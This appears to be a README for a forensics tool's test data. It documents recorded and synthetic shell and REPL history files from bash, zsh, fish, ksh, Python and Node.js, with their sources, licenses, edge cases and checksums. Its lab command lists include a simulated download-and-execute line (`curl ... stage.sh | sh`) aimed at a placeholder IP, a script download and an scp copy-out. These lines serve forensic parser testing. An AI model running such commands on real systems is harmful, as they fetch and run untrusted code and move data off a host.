# Shell history test files

Public shell history files with their license beside them, history files that real shells and
REPLs wrote for these tests, and a set of damaged and unusual files written by
`make_synthetic.py`. `tests/shell_history_cli.rs` checks `parse-file shell-history` on all of
them, and on plaso's files against plaso's own expected values.

| Folder | Source | License | Expected (independent) |
| --- | --- | --- | --- |
| `plaso/` | [plaso](https://github.com/log2timeline/plaso)'s `test_data/bash_history`, `test_data/bash_history_desync`, `test_data/zsh_extended_history.txt` and `test_data/fish_history`, commit 34d63daad1beee52006f93de75ff17934700e3af (last changed in 61f7c41f, 2023-09-24). Unmodified | Apache-2.0, `plaso/LICENSE` and `plaso/NOTICE` | plaso's `tests/parsers/text_plugins/bash_history.py`, `tests/parsers/text_plugins/zsh_extended_history.py` and `tests/parsers/fish_history.py`: the number of entries, and the command and time of the entries they check |
| `lab/` | Written by the programs below on aarch64 Linux, driven under a pseudo-terminal with pexpect 4.9.0, each with its own `HOME=/home/analyst/work` (a temporary folder), `USER=analyst`, `LANG=C.UTF-8` and a `PATH` where `curl`, `ping`, `scp` and `ssh` do nothing. The files were then put in the folders Kumade collects them from (below) | RPL-1.5, like Juntei | Each program read its own file back (see below) |
| `synthetic/` | Written by `python3 -I make_synthetic.py` (deterministic): damaged and unusual files in each format, files with other names and empty files | RPL-1.5, like Juntei | Its own values |

## How the `lab/` files were made

The first command in most bash and zsh files is the setting typed at the start of the session.
Every session ended with `exit` (`.exit` for Node.js, `exit()` for Python), which is the last
entry of its file. The two libedit files were written by a program, not typed.

| File | Program | Commands typed |
| --- | --- | --- |
| `C/Users/analyst/.bash_history` | GNU bash 5.3.15(1)-release, `bash --norc --noprofile -i`, defaults (no `HISTTIMEFORMAT`, no `lithist`) | `HISTFILE=~/.bash_history`, `cd ~/cases`, `ls -la`, `# copy the share before the reboot`, `echo 'résumé' > notes.txt`, a `for` loop over `host01 host02` running `ping -c 1 "$host"` (three lines), a here-document writing `run.sh` (`cat <<'EOF' > run.sh`, `#!/bin/sh`, `whoami`, `EOF`), `curl -s http://198.51.100.7/stage.sh \| sh`, `echo 日本語` |
| `C/Users/analyst/AppData/Local/Packages/CanonicalGroupLimited.Ubuntu_79rhkp1fndgsc/LocalState/rootfs/home/analyst/.bash_history` | The same bash, with `HISTTIMEFORMAT='%F %T '` and `shopt -s lithist cmdhist histappend` (time stamp lines, and multi-line commands kept on several lines) | The same commands |
| `C/Users/analyst/AppData/Local/lxss/root/.sh_history` | The same bash in POSIX mode (`bash --posix`), which names its history file `.sh_history` | `id`, `uname -a`, a `for` loop over `*` running `echo "$f"` (three lines) |
| `C/Users/analyst/AppData/Local/Packages/CanonicalGroupLimited.Ubuntu_79rhkp1fndgsc/LocalState/rootfs/home/analyst/.zsh_history` | zsh 5.9.2, `zsh -f -i`, `setopt EXTENDED_HISTORY` | `unset zle_bracketed_paste; PS1='$ '; PS2='> '; HISTFILE=~/.zsh_history; SAVEHIST=1000; HISTSIZE=1000; setopt RCS; setopt EXTENDED_HISTORY`, `cd ~/cases`, `echo 日本語のメモ`, `sleep 2`, `: a command that starts with a colon`, a `for` loop (three lines), `print -r -- 'ends with a backslash\'`, `echo done \\`, `echo 'line one' \` and `'line two'` (one command on two lines), `scp report.zip analyst@host01:/tmp/` |
| `C/Users/analyst/AppData/Local/lxss/home/analyst/.zhistory` | The same zsh with `unsetopt EXTENDED_HISTORY` (no times) | The same commands, with `HISTFILE=~/.zhistory` and `unsetopt EXTENDED_HISTORY` |
| `C/Users/analyst/AppData/Local/Packages/CanonicalGroupLimited.Ubuntu_79rhkp1fndgsc/LocalState/rootfs/home/analyst/.local/share/fish/fish_history` | fish 4.9.3, `fish -i` with a `config.fish` that only sets the prompt | `cd cases`, `cat notes.txt`, `echo 日本語`, `echo 'back\\slash'`, a `for` loop (`for i in 1 2`, `echo $i`, `end`), `cat notes.txt` again (written twice; fish's `history` command lists it once), `curl -s http://198.51.100.7/stage.sh -o stage.sh` |
| `C/Users/analyst/AppData/Local/Packages/CanonicalGroupLimited.Ubuntu_79rhkp1fndgsc/LocalState/rootfs/root/.sh_history` | ksh 93u+m/1.0.10 2024-08-01, `ksh93 -i` with `HISTFILE` set | `cd ~/cases`, `echo 日本語`, a `for` loop (three lines), `print hello`, `r print` (ksh writes `r print`, cancels it and writes `print hello`), `uname -a` |
| `C/Users/analyst/.python_history` | Python 3.14.10, `python3 -q` with `TERM=xterm` (the new REPL, `_pyrepl`) | `import os`, `print('日本語')`, `def double(x):` and `return x * 2` (the REPL indents the second line itself) and an empty line, `double(21)`, `os.getcwd()`. The new REPL did not save the first command of the session (`import os`), in this run and in a test run with an existing empty history file |
| `C/Users/analyst/AppData/Local/Packages/CanonicalGroupLimited.Ubuntu_79rhkp1fndgsc/LocalState/rootfs/home/analyst/.python_history` | The same Python with `PYTHON_BASIC_REPL=1` (GNU readline 8.3: one line per entry) | The same commands, with `    return x * 2` typed with its indentation |
| `C/Users/analyst/AppData/Local/wsl/Debian/rootfs/home/analyst/.python_history` | libedit 3.1-20260512 (Debian's libedit2 3.1-20260512-1): a small C program that calls `add_history()` for each entry and then `write_history()`, the calls CPython's `readline` module makes when it is built against libedit (as on macOS), in a UTF-8 locale | Entries `import os`, `print('日本語')`, `x = 'tab<TAB>here'` (with a tab), `path = "C:\\Users\\analyst"`, `for i in range(3):` and `    print(i)` as one entry, `os.getcwd()` |
| `C/Users/analyst/AppData/Local/wsl/Debian/rootfs/root/.python_history` | The same program in the C locale (libedit escapes the bytes of non-ASCII characters) | Entries `print('日本語')` and `s = 'a b'` |
| `C/Users/analyst/.node_repl_history` | Node.js v22.17.0, `node` | `const os = require('os')`, `1 + 1`, `function double(x) {`, `  return x * 2` and `}`, `double(21)`, `'日本語'` |
| `C/WSL/kali-linux/rootfs/home/analyst/.node_repl_history` (a distribution imported with `wsl --import` to `C:\WSL\kali-linux`) | Node.js v24.22.2 (Debian's nodejs 24.22.2), `node` | The same commands (Node.js 24 keeps the function as one entry) |
| `other/stale-tail.node_repl_history` | Node.js v22.17.0 with `NODE_REPL_HISTORY_SIZE=2` | `require('fs').readFileSync('/etc/hostname', 'utf8')`, `1 + 1`, `2 + 2`. Node.js writes the history over the start of the file without shortening it, so the end of the older, longer first line is left behind the two entries it kept: the last line reads `2 + 2re('fs').readFileSync('/etc/hostname', 'utf8')` |

How each program reads its file back, compared with `parse-file shell-history`: `history -r`
with `HISTTIMEFORMAT` set (bash), `fc -R` and `fc -lt '%s' -D` (zsh), `history --show-time`
(fish), `hist -lnN` (ksh), `_pyrepl.readline`'s `read_history_file` (Python 3.14),
libedit's `read_history()`, and `repl.setupHistory()` (Node.js 24). They agree on every
command and time of the `lab/` and `plaso/` files except where the documentation describes a
difference: bash reads each line of `plaso/bash_history_desync` as a command because the file
does not start with a time stamp, and gives untimed entries the time it reads the file.

## `synthetic/`

| File | What it holds |
| --- | --- |
| `edge.bash_history` | A comment and a command before the first time stamp, CR LF, lines bash reads as time stamps that are not times (`#1 is not a time`, `#0`, a number too large, `#5`), a time stamp without a command, invalid UTF-8, a here-document and a last line without a line feed |
| `edge.zsh_history` | A line that starts with `:` but is not an extended line, a start time of 0, an octal start time, a finish time instead of an elapsed time (as older zsh wrote), a lone Meta byte, `\:` at the start, a NUL byte and a last line that ends with a backslash |
| `edge.fish_history` | `\\` and `\n` escapes, `added_when`, an escape fish does not know, a time that is not a number, stray lines and YAML lines, a key fish does not know, `paths`, a line that starts with NUL, a `- cmd` line without a colon, an item without a time and a last line without a line feed |
| `libedit.python_history` | libedit's escapes (`\011`, `\M-`, `\^`, `\x`), escapes libedit cannot read, an empty line |
| `unfinished.python_history` | A multi-line command of the new REPL whose last line is missing |
| `crlf.python_history`, `crlf.node_repl_history` | Windows line breaks (CR LF) |
| `edge.sh_history` | ksh93: a command run again with `r` (written, cancelled and followed by the command that ran), a command-number mark and a last command cut short |
| `marks.sh_history` | ksh93 marks ksh does not write: a cancel mark with nothing to cancel and a lone `0x82` |
| `version7.sh_history`, `header-only.sh_history` | A ksh header with an unknown version, and a file with only the first byte of the header |
| `long-line.bash_history` | A 70,005-byte command, longer than a 64 KiB read buffer, then `ls` |
| `empty.bash_history` | An empty file |
| `history.log`, `notes.txt` | Files with other names given with `-f`: one in zsh's extended format, one plain text |

SHA-256:

```
a3819ee06b45e9b6a189196c285b887bb0eb85c17dd0cfab3ee33e59dbc8e2a0  lab/C/Users/analyst/.bash_history
4c85e0970940401c2795ec9396aa70a0157e53da0be53ac76a1ace3134b49226  lab/C/Users/analyst/.node_repl_history
d493738682c67fbacdb74d696b8d4ee4f825de96657abe1a89ae2f84e20c074d  lab/C/Users/analyst/.python_history
e4b53bca87586046ca930ea101e1a02247cda3bd28db076547a58db846302e9d  lab/C/Users/analyst/AppData/Local/Packages/CanonicalGroupLimited.Ubuntu_79rhkp1fndgsc/LocalState/rootfs/home/analyst/.bash_history
706fd51941e82f969e10244f0d4b5957058841010207276637d2db332838359f  lab/C/Users/analyst/AppData/Local/Packages/CanonicalGroupLimited.Ubuntu_79rhkp1fndgsc/LocalState/rootfs/home/analyst/.local/share/fish/fish_history
7a92014f1c3c3b8d16c0bdb7a2a975e609bea68b0fb58027ca0a1a3fafeab034  lab/C/Users/analyst/AppData/Local/Packages/CanonicalGroupLimited.Ubuntu_79rhkp1fndgsc/LocalState/rootfs/home/analyst/.python_history
1838bc2998ea23b56a0ee824a38228407c1a0e7afcbdbd925a7bdb4b40b453bc  lab/C/Users/analyst/AppData/Local/Packages/CanonicalGroupLimited.Ubuntu_79rhkp1fndgsc/LocalState/rootfs/home/analyst/.zsh_history
5a9c5aa9118550d3b866cee32e1a80bb49db35aab28e5368aa1ef0a72e67895f  lab/C/Users/analyst/AppData/Local/Packages/CanonicalGroupLimited.Ubuntu_79rhkp1fndgsc/LocalState/rootfs/root/.sh_history
244e25e65020fb0c7468b453ed81d0e57c118bfd4e0792de0ea9d6c97167f04d  lab/C/Users/analyst/AppData/Local/lxss/home/analyst/.zhistory
974c242b1563175797fc178bdc7bfe07a7b242923d2518fab9a4075d5708e7fe  lab/C/Users/analyst/AppData/Local/lxss/root/.sh_history
569d2cdc9c07e8b668fcb2facfd3775f04d1057f52806bd160619b443b1a421c  lab/C/Users/analyst/AppData/Local/wsl/Debian/rootfs/home/analyst/.python_history
2ee7da071ac4cac403d57b338701dfe4a2e203b1828af201d7f6d978cd9181ee  lab/C/Users/analyst/AppData/Local/wsl/Debian/rootfs/root/.python_history
a0c34c05cc5799b1e159fda323de3cf1b3e30c15cba67821fd0cc4c35d5e4148  lab/C/WSL/kali-linux/rootfs/home/analyst/.node_repl_history
45d68e3cb02ef20eae0a5fd91ba2af81dd1d57e1043b392680a695499427711b  lab/other/stale-tail.node_repl_history
ebba51b0ae5bc730c2623366b9de875dfc69a9c679dca00fe6b85695440a6586  plaso/bash_history
12489b934feff3b09475bbee10739ea08ad4b69b4f11142cdad62f96a910c7bf  plaso/bash_history_desync
20be8371385152342d97033b2e9dac50e043291a3556f56902bc2ad92a394a79  plaso/fish_history
264daefbd5c1cdfc7bb443ab4c01be24c01021c7fcb789fd8d019065b6828ebf  plaso/zsh_extended_history.txt
```

The `synthetic/` files are written again, byte for byte, by `python3 -I make_synthetic.py`.
